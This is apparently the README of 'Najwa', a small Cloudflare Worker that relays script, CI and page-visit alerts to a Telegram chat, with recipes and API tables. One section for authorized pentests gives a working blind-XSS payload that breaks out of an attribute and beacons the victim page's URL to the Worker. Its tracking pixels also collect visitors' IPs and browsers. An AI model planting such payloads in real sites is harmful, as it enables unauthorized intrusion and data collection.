<h1 align="center">Najwa <sub dir="rtl">نجوى</sub></h1>

<p align="center" dir="rtl"><b>راسل نفسك على تيليجرام من أي سكربت أو صفحة</b></p>
<p align="center">Message yourself on Telegram from any script, CI job, or web page</p>

<p align="center">
  <a href="https://github.com/raaqimorg/najwa/actions/workflows/ci.yml"><img alt="CI" src="https://github.com/raaqimorg/najwa/actions/workflows/ci.yml/badge.svg"></a>
  <a href="LICENSE"><img alt="Code: MIT" src="https://img.shields.io/badge/code-MIT-blue.svg"></a>
</p>

Najwa is a tiny Cloudflare Worker that sends you a Telegram message when a script calls it or someone visits your page. It keeps your bot token to itself, and hands your scripts a key you can rotate in one command.

## What it does

- **One call from anywhere.** `POST /send` with a message, from a shell script, a cron job, or GitHub Actions.
- **Visit alerts.** One tag on a web page tells you who visited, from where, and on what browser.
- **Your token stays put.** Scripts hold a key you can rotate in one command. The bot token never leaves the Worker.
- **Long messages just work.** Messages over 4,000 characters arrive in numbered parts, and no character can break one.
- **Off until you turn it on.** Each route stays off until you set its key.
- **Free to run.** It fits in Cloudflare's free Workers plan.

## Install

You need a Telegram account and a Cloudflare account.

**1. Make a bot.** Message [@BotFather](https://t.me/botfather), send `/newbot`, and follow the prompts. BotFather gives you the bot token.

**2. Find your chat ID.** Send your bot any message, then open `https://api.telegram.org/bot<TOKEN>/getUpdates` and copy the number in `"chat":{"id":...}`.

> [!TIP]
> For a group, add the bot to the group, send a message there, and open the same URL. A group's ID starts with `-`.

**3. Make the keys.** Set only the keys for the routes you want.

```bash
openssl rand -hex 32   # SEND_KEY, for POST /send
openssl rand -hex 16   # PING_KEY, for /ping
```

**4. Deploy.** Press the button. It copies this repo to your GitHub account, asks for the four values from steps 1 to 3, and deploys the Worker.

[![Deploy to Cloudflare](https://deploy.workers.cloudflare.com/button)](https://deploy.workers.cloudflare.com/?url=https://github.com/raaqimorg/najwa)

<details>
<summary><b>Deploy by hand instead</b></summary>
<br>

With [Bun](https://bun.sh):

```bash
bun install
bunx wrangler secret put TELEGRAM_BOT_TOKEN
bunx wrangler secret put TELEGRAM_CHAT_ID
bunx wrangler secret put SEND_KEY
bunx wrangler secret put PING_KEY
bun run deploy
```

</details>

Wrangler prints the Worker's address, such as `https://najwa.<you>.workers.dev`. To change the name, edit `name` in `wrangler.toml`.

## Use it

```bash
curl -X POST https://najwa.<you>.workers.dev/send \
  -H "Authorization: Bearer $SEND_KEY" \
  -H "Content-Type: application/json" \
  -d '{"message": "Deploy finished"}'
```

> [!WARNING]
> Never put `SEND_KEY` in a web page: anyone who reads the page can then message you. `/send` sends no CORS headers, so browsers block calls to it from other sites.

### The `najwa` command

Most recipes below use this small script. It takes the message as arguments or from a pipe, and `jq` turns it into JSON, so quotes, new lines, and emoji arrive intact. It needs `curl` and `jq`.

```bash
mkdir -p ~/.local/bin
cat > ~/.local/bin/najwa <<'EOF'
#!/bin/sh
set -eu
if [ "$#" -gt 0 ]; then message="$*"; else message="$(cat)"; fi
jq -n --arg message "$message" '{message: $message}' |
  curl -fsS -m 10 -X POST "$NAJWA_URL/send" \
    -H "Authorization: Bearer $NAJWA_SEND_KEY" \
    -H "Content-Type: application/json" \
    --data-binary @- > /dev/null
EOF
chmod +x ~/.local/bin/najwa
```

Then add the address and the key to your shell profile, such as `~/.zshrc`:

```bash
export NAJWA_URL="https://najwa.<you>.workers.dev"
export NAJWA_SEND_KEY="<your SEND_KEY>"
```

```bash
najwa "Hello from my laptop"
```

The command exits non-zero when the Worker refuses the message, so a script can tell.

### From code

Python, with nothing to install:

```python
import json, os, urllib.request

urllib.request.urlopen(urllib.request.Request(
    os.environ["NAJWA_URL"] + "/send",
    data=json.dumps({"message": "Training finished"}).encode(),
    headers={
        "Authorization": "Bearer " + os.environ["NAJWA_SEND_KEY"],
        "Content-Type": "application/json",
    },
), timeout=10)
```

JavaScript, in Node, Bun, Deno, or another Worker:

```js
await fetch(`${process.env.NAJWA_URL}/send`, {
  method: 'POST',
  headers: {
    Authorization: `Bearer ${process.env.NAJWA_SEND_KEY}`,
    'Content-Type': 'application/json',
  },
  body: JSON.stringify({ message: 'Import finished' }),
});
```

## Recipes

| Tell me when...                                  | Recipe                                                    |
| ------------------------------------------------ | --------------------------------------------------------- |
| a long build, test run, or training job finishes | [Long commands](#when-a-long-command-finishes)            |
| a nightly backup or cron job fails               | [Cron jobs](#when-a-cron-job-fails)                       |
| a cron job stops running at all                  | [Healthchecks.io](#when-a-cron-job-stops-running)         |
| my site goes down, and when it comes back        | [Uptime Kuma](#when-your-site-goes-down)                  |
| a deploy breaks in CI                            | [GitHub Actions](#when-ci-fails)                          |
| Claude Code needs my answer or my permission     | [Claude Code hooks](#when-claude-code-needs-you)          |
| someone logs in to my server over SSH            | [SSH logins](#when-someone-logs-in-to-your-server)        |
| a systemd service on my server fails             | [systemd](#when-a-systemd-service-fails)                  |
| a Home Assistant automation wants to reach me    | [Home Assistant](#when-a-home-assistant-automation-fires) |
| someone opens my CV or presses a button          | [Visits and clicks](#hear-about-visits)                   |
| a blind-XSS payload fires in an authorized test  | [Blind XSS](#when-a-blind-xss-payload-fires)              |

### When a long command finishes

```bash
bun run build; najwa "Build finished with exit code $?"
```

Send the last lines of the output too. A long log arrives in numbered parts.

```bash
pytest 2>&1 | tail -n 40 | najwa
```

### When a cron job fails

Cron starts with an empty environment, so set the two values at the top of the crontab (`crontab -e`) and call the command by its full path:

```cron
NAJWA_URL=https://najwa.<you>.workers.dev
NAJWA_SEND_KEY=<your SEND_KEY>

0 3 * * * restic backup /srv > /tmp/backup.log 2>&1 || { echo "Backup failed on $(hostname)"; tail -n 30 /tmp/backup.log; } | /home/<you>/.local/bin/najwa
```

You hear nothing on a good night, and the error on a bad one.

### When a cron job stops running

A failing job can tell you. A job that never starts cannot: the server is off, or cron is broken. [Healthchecks.io](https://healthchecks.io) waits for a ping from each run and alerts you when one is late. Its free plan covers 20 checks, and you can host it yourself.

1. Create a check, and end the cron line with its ping: `&& curl -fsS -m 10 --retry 5 https://hc-ping.com/<uuid>`.
2. Under **Integrations**, add a **Webhook**. For both **down** and **up** events, use `POST` to `https://najwa.<you>.workers.dev/send` with these headers:

   ```text
   Authorization: Bearer <your SEND_KEY>
   Content-Type: application/json
   ```

3. Set the request body for **down**, then the same with `🟢 $NAME is back` for **up**:

   ```json
   { "message": "🔴 $NAME missed its schedule" }
   ```

Healthchecks puts the check's name in place of `$NAME` as it is, so keep `"` and `\` out of check names.

### When your site goes down

[Uptime Kuma](https://github.com/louislam/uptime-kuma) is a monitor you host yourself. Add a notification of type **Webhook**:

- **Post URL:** `https://najwa.<you>.workers.dev/send`
- **Request Body:** Custom Body, with Uptime Kuma's `json` filter so quotes in the text stay valid JSON:

  ```liquid
  {"message": {{ msg | json }}}
  ```

- **Additional Headers:**

  ```json
  { "Authorization": "Bearer <your SEND_KEY>", "Content-Type": "application/json" }
  ```

You get a message that starts `[My site] [🔴 Down]` and gives the error, and another when the site is up again.

### When CI fails

Store the key as a secret named `NAJWA_SEND_KEY` and the address as a variable named `NAJWA_URL`, then add this as the last step of a job:

```yaml
- name: Tell Telegram
  if: failure()
  env:
    NAJWA_URL: ${{ vars.NAJWA_URL }}
    NAJWA_SEND_KEY: ${{ secrets.NAJWA_SEND_KEY }}
    MESSAGE: |
      ❌ ${{ github.repository }}: ${{ github.workflow }} failed on ${{ github.ref_name }}
      ${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }}
  run: |
    jq -n --arg message "$MESSAGE" '{message: $message}' |
      curl -fsS -X POST "$NAJWA_URL/send" \
        -H "Authorization: Bearer $NAJWA_SEND_KEY" \
        -H "Content-Type: application/json" \
        --data-binary @-
```

Use `if: always()` to hear about every run. The values pass through `env`, not into the script itself, so a branch name cannot inject a command. GitHub's runners have `jq` installed.

### When Claude Code needs you

Claude Code runs a [hook](https://code.claude.com/docs/en/hooks) when it waits for your permission, or when it has waited about a minute for your reply. Both fire only when you seem to be away from the terminal. With the [`najwa` command](#the-najwa-command) installed, add this to `~/.claude/settings.json`:

```json
{
  "hooks": {
    "Notification": [
      {
        "matcher": "permission_prompt|idle_prompt",
        "hooks": [
          {
            "type": "command",
            "command": "jq -r '\"\\(.cwd | split(\"/\") | last): \\(.message)\"' | ~/.local/bin/najwa",
            "async": true
          }
        ]
      }
    ]
  }
}
```

You get a message such as `najwa: Claude needs your permission to use Bash`. Claude Code passes its environment to the hook, so start it from a shell that exports `NAJWA_URL` and `NAJWA_SEND_KEY`.

### When someone logs in to your server

PAM runs a script on each SSH login. Install the [`najwa` command](#the-najwa-command) at `/usr/local/bin/najwa`, then:

```bash
sudo tee /etc/najwa.env > /dev/null <<'EOF'
NAJWA_URL=https://najwa.<you>.workers.dev
NAJWA_SEND_KEY=<your SEND_KEY>
EOF
sudo chmod 600 /etc/najwa.env

sudo tee /usr/local/bin/najwa-login > /dev/null <<'EOF'
#!/bin/sh
[ "$PAM_TYPE" = "open_session" ] || exit 0
. /etc/najwa.env
export NAJWA_URL NAJWA_SEND_KEY
/usr/local/bin/najwa "SSH login on $(hostname): $PAM_USER from ${PAM_RHOST:-unknown}" || true
EOF
sudo chmod 755 /usr/local/bin/najwa-login

echo 'session optional pam_exec.so /usr/local/bin/najwa-login' | sudo tee -a /etc/pam.d/sshd
```

`optional` means a failed message never blocks a login. This needs `UsePAM yes` in `sshd_config`, the default on Debian and Ubuntu. Keep a second session open while you test it.

### When a systemd service fails

`systemd` can start one unit when another fails. Reuse the `/etc/najwa.env` file and the [`najwa` command](#the-najwa-command) from the SSH recipe, then add a template unit at `/etc/systemd/system/najwa-failure@.service`:

```ini
[Unit]
Description=Tell Telegram that %i failed

[Service]
Type=oneshot
EnvironmentFile=/etc/najwa.env
ExecStart=/usr/local/bin/najwa "🔴 %i failed on %H"
```

Then tell each service you care about to call it. Run `sudo systemctl edit backup.service` and add:

```ini
[Unit]
OnFailure=najwa-failure@%n.service
```

`%n` passes the failed unit's name, which `%i` fills in, and `%H` is the hostname. Run `sudo systemctl daemon-reload` after. The alert unit sends a message and nothing else, so a failure in it has no `OnFailure` of its own to fire.

### When a Home Assistant automation fires

Home Assistant calls `/send` with a [`rest_command`](https://www.home-assistant.io/integrations/rest_command/). Put the key in `secrets.yaml`, with `Bearer` in front:

```yaml
najwa_send_key: Bearer <your SEND_KEY>
```

Add the command to `configuration.yaml`:

```yaml
rest_command:
  najwa:
    url: https://najwa.<you>.workers.dev/send
    method: POST
    content_type: application/json
    headers:
      authorization: !secret najwa_send_key
    payload: '{"message": {{ message | to_json }}}'
```

Any automation can now message you. The `to_json` filter keeps quotes and new lines in the text valid JSON:

```yaml
actions:
  - action: rest_command.najwa
    data:
      message: "The garage door has been open for 10 minutes"
```

### Services that cannot call `/send`

GitHub webhooks, Stripe, and most other webhook senders post their own JSON, and you cannot add the `Authorization` header or a `message` field. They need a small relay that reads their payload and calls `/send`. Najwa leaves that out to stay one Worker with two routes.

## Hear about visits

Add one of these to your page, with your `PING_KEY`:

```html
<script>
  navigator.sendBeacon('https://najwa.<you>.workers.dev/ping?key=PING_KEY');
</script>
```

```html
<img src="https://najwa.<you>.workers.dev/ping?key=PING_KEY" alt="" width="1" height="1">
```

The Worker answers `204` at once and then sends you a message like this:

```text
Visit
Page: https://example.com/about
Time: 2026-12-05T10:00:00.000Z
IP: 203.0.113.7 (SA)
Browser: Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) ...
Language: ar-SA,ar;q=0.9
```

`Page` comes from the browser's `Referer` header. Add your own query parameters, such as `&page=pricing`, and they appear on a `Query` line. The key never appears in the message.

### Know when someone opens your CV

Put the tag only on the page you care about, and name it:

```html
<img src="https://najwa.<you>.workers.dev/ping?key=PING_KEY&page=cv" alt="" width="1" height="1">
```

Share that page's link in a job application, and you hear the moment someone opens it, with their country and device.

### Know when someone presses a button

`sendBeacon` still delivers when the click leaves the page, such as a download:

```html
<a href="/najwa-guide.pdf" onclick="navigator.sendBeacon('https://najwa.<you>.workers.dev/ping?key=PING_KEY&event=download')">Download the guide</a>
```

The message carries `Query: event=download`.

### When a blind-XSS payload fires

For a pentester, `/ping` is a callback: a payload that reaches it tells you an injection ran, and where. Use this only against targets you are authorized to test.

Point your payload at `/ping` and pass the page it ran on:

```html
"><script>new Image().src="https://najwa.<you>.workers.dev/ping?key=PING_KEY&u="+encodeURIComponent(location.href)</script>
```

When the script runs in the victim's browser, you get a message like this, with the page, the IP and country, and the browser:

```text
Visit
Page: https://admin.target.test/tickets/42
Query: u=https%3A%2F%2Fadmin.target.test%2Ftickets%2F42
IP: 198.51.100.9 (DE)
Browser: Mozilla/5.0 ...
```

`Page` comes from the browser's `Referer`, which gives you the origin for free, but a strict `Referrer-Policy` can strip it. The `u` parameter does not depend on that, so it is the reliable field.

Najwa tells you a payload fired and gives you that much context. It is not a full blind-XSS platform: it does not take a screenshot or read the DOM, and it clips each line at 300 characters, so a whole cookie or page source does not fit. Send a short fact such as `location.href` or `document.domain`, not the page. For cookie, DOM, and screenshot capture, run [XSS Hunter](https://github.com/mandatoryprogrammer/xsshunter-express).

The key sits in the payload in plain sight, and everything the message shows is attacker or victim controlled, the same as any visit. The notes under [About the ping key](#about-the-ping-key) apply: treat each link in a message as a link from a stranger.

### About the ping key

The ping key is not a secret: anyone who reads your page's source can see it.

- It keeps crawlers and scanners out of your chat, not people.
- Anyone with it can send you a visit with any `Page`, `Query`, or `Browser` text, links included. Treat those links as links from a stranger.
- Change it at any time with `wrangler secret put PING_KEY`.
- To cap how often it fires, add a [rate limiting rule](https://developers.cloudflare.com/waf/rate-limiting-rules/) or the [Workers rate limiting binding](https://developers.cloudflare.com/workers/runtime-apis/bindings/rate-limit/).

> [!WARNING]
> **Privacy.** `/ping` sends your visitors' IP addresses, browsers, and languages to your Telegram chat. That is personal data in many places, including the EU under the GDPR. Say so in your privacy policy, and leave `PING_KEY` unset if you do not need it.

## API

### Routes

| Route              | Key                                | Does                                          |
| ------------------ | ---------------------------------- | --------------------------------------------- |
| `POST /send`       | `Authorization: Bearer <SEND_KEY>` | Sends the JSON body's `message` to your chat. |
| `GET` `POST /ping` | `?key=<PING_KEY>` in the URL       | Answers `204` and sends you a visit message.  |

### What `/send` answers

| Status | Body                               | When                                                                 |
| ------ | ---------------------------------- | -------------------------------------------------------------------- |
| `200`  | `{"parts": 1}`                     | Telegram took every part.                                            |
| `400`  | `{"error": "..."}`                 | The body is not JSON with a non-empty `message` string.              |
| `401`  | `{"error": "..."}`                 | The key is missing or wrong.                                         |
| `404`  | `{"error": "Not found"}`           | `SEND_KEY` is not set, so the route is off.                          |
| `413`  | `{"error": "..."}`                 | The message needs more than 10 parts (about 40,000 characters).      |
| `429`  | `{"error": "...", "sentParts": 0}` | Telegram is throttling the chat. Wait for the `Retry-After` seconds. |
| `500`  | `{"error": "..."}`                 | `TELEGRAM_BOT_TOKEN` or `TELEGRAM_CHAT_ID` is not set.               |
| `502`  | `{"error": "...", "sentParts": 0}` | Telegram refused a part. The error gives Telegram's reason.          |

A message longer than 4,000 characters goes out in parts, labelled `Part 1/3` and so on, one second apart. The Worker splits at a line break or a space where it can. When a part fails, `sentParts` says how many went out before it.

### Configuration

Set each value as a Worker secret, or in `.dev.vars` for local development.

| Secret               | Required | Purpose                                                   |
| -------------------- | -------- | --------------------------------------------------------- |
| `TELEGRAM_BOT_TOKEN` | Yes      | The token @BotFather gives your bot.                      |
| `TELEGRAM_CHAT_ID`   | Yes      | The chat the Worker messages.                             |
| `SEND_KEY`           | No       | The bearer key for `POST /send`. Unset turns `/send` off. |
| `PING_KEY`           | No       | The key in the `/ping` URL. Unset turns `/ping` off.      |

## How it works

```mermaid
flowchart LR
    A["Script or CI job"] -- "POST /send<br/>Bearer SEND_KEY" --> W["Najwa<br/>(Cloudflare Worker)"]
    B["Web page"] -- "GET /ping?key=PING_KEY" --> W
    W -- "Bot API" --> T["Your Telegram chat"]
```

The code is written with [Effect](https://effect.website) ([why](docs/exceptions.md)). Each file has its tests beside it.

| Part                                 | Role                                                    |
| ------------------------------------ | ------------------------------------------------------- |
| [`src/worker.ts`](src/worker.ts)     | The routes, their keys, and their answers               |
| [`src/telegram.ts`](src/telegram.ts) | Splits a message into parts and sends them              |
| [`src/visit.ts`](src/visit.ts)       | Writes the visit message                                |
| [`scripts/check/`](scripts/check)    | The git guards for the commit email and forbidden terms |

## Develop

You need [Bun](https://bun.sh) 1.4 or later.

```bash
git clone https://github.com/raaqimorg/najwa.git
cd najwa
cp .dev.vars.example .dev.vars   # then fill in your values
bun install                      # also turns on the git hooks
bun run dev                      # http://localhost:8787
bun run ci                       # format, lint, types, and tests
```

After you change `wrangler.toml` or the compatibility date, run `bun run types` to rewrite `worker-configuration.d.ts`.

## Contributing

Report a problem or suggest a change with the [issue forms](https://github.com/raaqimorg/najwa/issues/new/choose). To change code:

1. Open an issue.
2. Fork the repo, and branch off `main`.
3. Run `bun run ci`.
4. Open a pull request into `main`, with `Closes #<issue>` in its description.

[`CONTRIBUTING.md`](.github/CONTRIBUTING.md) gives the full steps. [`AGENTS.md`](AGENTS.md) gives the layout and the rules, written for AI agents and useful to anyone.

## Contact

[Raaqim](https://raaqim.org) maintains Najwa.

| For                                                             | Use                                                                     |
| --------------------------------------------------------------- | ----------------------------------------------------------------------- |
| A problem or an idea                                            | The [issue forms](https://github.com/raaqimorg/najwa/issues/new/choose) |
| A security report, kept private ([policy](.github/SECURITY.md)) | **Report a vulnerability** on the repository's Security tab             |
| Anything else                                                   | contact@raaqim.org                                                      |

## License

The code is [MIT](LICENSE). [`NOTICE`](NOTICE) lists any third-party material and its terms. The code of conduct is adapted from the [Contributor Covenant](https://www.contributor-covenant.org) 2.1.

<br>

<p align="center" dir="rtl">قَالَ رَسُولُ اللَّهِ ﷺ: «الْكَلِمَةُ الطَّيِّبَةُ صَدَقَةٌ»<br><sub>رواه البخاري (٢٩٨٩)</sub></p>
